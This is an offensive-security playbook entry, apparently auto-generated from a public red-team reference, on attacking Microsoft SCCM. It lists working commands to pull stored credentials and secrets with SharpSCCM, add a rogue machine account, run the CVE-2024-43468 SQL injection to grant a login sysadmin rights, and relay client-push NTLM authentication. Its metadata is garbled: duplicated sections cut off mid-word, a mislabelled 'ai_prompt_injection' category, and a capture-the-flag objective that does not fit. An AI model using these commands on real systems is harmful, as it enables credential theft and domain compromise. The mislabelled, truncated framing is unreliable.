# Deployment - SCCM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5510B82C5D099D0`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/deployment-sccm.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/deployment-sccm.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Application Deployment is a process that involves packaging software applications and distributing them to selected computers or devices within an organization Tools: PowerShellMafia/PowerSCCM - PowerShell module to interact with SCCM deployments nettitude/MalSCCM - Abuse local or remote SCCM servers to deploy malicious applications to hosts they manage Exploitation: Using SharpSCCM .\SharpSCCM.exe get devices --server --site-code .\SharpSCCM.exe exec -d -r .\SharpSCCM.exe exec -d WS01 -p "C:\Windows\System32\ping {target_ip}" -s --debug Compromise client, use locate to find management server MalSCCM.exe locate Enumerate over WMI as an administrator of the Distribution Point MalSCCM.exe insp

## Concept

Application Deployment is a process that involves packaging software applications and distributing them to selected computers or devices within an organization Tools: PowerShellMafia/PowerSCCM - PowerShell module to interact with SCCM deployments nettitude/MalSCCM - Abuse local or remote SCCM servers to deploy malicious applications to hosts they manage Exploitation: Using SharpSCCM .\SharpSCCM.exe get devices --server --site-code .\SharpSCCM.exe exec -d -r .\SharpSCCM.exe exec -d WS01 -p "C:\Windows\System32\ping {target_ip}" -s --debug Compromise client, use locate to find management server MalSCCM.exe locate Enumerate over WMI as an administrator of the Distribution Point MalSCCM.exe insp

## Objective

Reproduce the documented solution for Deployment - SCCM and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CRED-2 Request a policy containing credentials
- Unauthenticated SQL Injection - CVE-2024-43468
- ELEVATE 2 - NTLM Relay with Automatic Client Push Authentication

## Tools

python, file, bloodhound

## Phases

### analysis: CRED-2 Request a policy containing credentials

Misconfiguration-Manager - CRED-2 Requirements: PKI certificates are not required for client authentication Domain accounts credential Exploitation: Create a machine or compromise an existing one, then request policies such as NAAConfig Easy mode using SharpSCCM Stealthy mode by creating a computer. Create a machine account with a specific password: <REDACTED_SECRET> -computer-name 'customsccm$' -computer-pass 'YourStrongPassword123*' 'sccm.lab/carol:SCCMftw' -dc-ip {target_ip} In your /etc/hosts

```bash
addcomputer.py -computer-name 'attacker$' -computer-pass P@ssw0rd -dc-ip {target_ip} lab.lan/user:'P@ssw0rd'
SharpSCCM.exe get naa -r newdevice -u attacker$ -p P@ssw0rd
SharpSCCM get naa
SharpSCCM get secrets -u  -p
```

### exploitation: Unauthenticated SQL Injection - CVE-2024-43468

synacktiv/CVE-2024-43468 - Microsoft Configuration Manager (ConfigMgr / SCCM) 2403 Unauthenticated SQL injections (CVE-2024-43468) exploit

```bash
CVE-2024-43468.py -t cmc.corp.local -sql "create login [CORP\user1] from windows ; exec master.dbo.sp_addsrvrolemember [CORP\user1], 'sysadmin'"
mssqlclient.py -debug -windows-auth 'CORP/user1:xxx'@cmc-db.corp.local
SQL> select name from sysdatabases where name like 'CM_%'
```

### analysis: ELEVATE 2 - NTLM Relay with Automatic Client Push Authentication

Requirements: Automatic site-wide client push installation enabled Automatic site device approval Fallback authentication to NTLM Exploitation:

```bash
SharpSCCM.exe invoke client-push -t {target_ip}
ntlmrelayx.py -t mssql01.lab.lan -smb2support
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/deployment-sccm.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/deployment-sccm.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
